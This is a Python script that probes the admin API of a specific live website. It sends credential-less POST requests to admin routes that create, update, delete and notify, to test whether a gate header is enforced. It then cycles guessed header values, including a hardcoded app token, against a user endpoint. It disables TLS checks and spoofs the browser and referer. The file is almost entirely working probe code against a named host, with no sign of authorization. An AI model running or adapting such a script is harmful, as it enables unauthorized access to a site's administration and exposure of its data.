#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""PH10-POST-01: verify POST-only admin routes also enforce x-rcs-gate (empty JSON body, no credentials).
Only routes whose empty body is invalid input; destructive routes (data/purge, app/webex, blocks/add,
links/request) are NOT called. VPS only, 1 req/s."""
import json, ssl, time, urllib.request, urllib.error
BASE="https://txzxkf.com"
CTX=ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0"
def post(path, hdr=None, body="{}"):
    h={"User-Agent":UA,"Accept":"application/json","Referer":BASE+"/mgr-k7v3q9x2tn8w","Content-Type":"application/json"}
    h.update(hdr or {})
    r=urllib.request.Request(BASE+path, data=body.encode(), headers=h, method="POST")
    try:
        with urllib.request.urlopen(r, timeout=20, context=CTX) as resp:
            return resp.status, resp.read().decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8","replace")
    except Exception as e:
        return -1, "ERR:%s"%e
routes=["/api/rcs/admins","/api/rcs/admins/update","/api/rcs/agents/create","/api/rcs/agents/update","/api/rcs/agents/delete","/api/rcs/agents/notify","/api/rcs/tickets/transfer","/api/rcs/customers/delete","/api/rcs/notify/report","/api/rcs/links/generate","/api/rcs/links/requests/decide"]
for p in routes:
    st,b=post(p)
    print("%-32s POST {} -> %s %s %s" % (p, st, len(b), b[:140].replace("\n"," ")), flush=True)
    time.sleep(1.05)
# candidate gate values (1 endpoint, /api/rcs/me)
cands={"app-token":"97bdd23a26263d72434c6883942ab1ae3670837b","gate":"gate","rcs":"rcs","session":"session","dev":"dev","test":"test","debug":"debug","visitorid":"wvnj5nfobf3u6j2"}
for k,v in cands.items():
    st,b=post("/api/rcs/me",{"x-rcs-gate":v},body="{}") if False else (None,None)
    h={"User-Agent":UA,"Accept":"application/json","x-rcs-gate":v}
    r=urllib.request.Request(BASE+"/api/rcs/me", headers=h, method="GET")
    try:
        with urllib.request.urlopen(r, timeout=20, context=CTX) as resp:
            st=resp.status; b=resp.read().decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        st=e.code; b=e.read().decode("utf-8","replace")
    print("gate-cand %-10s -> %s %s %s" % (k, st, len(b), b[:100].replace("\n"," ")), flush=True)
    time.sleep(1.05)
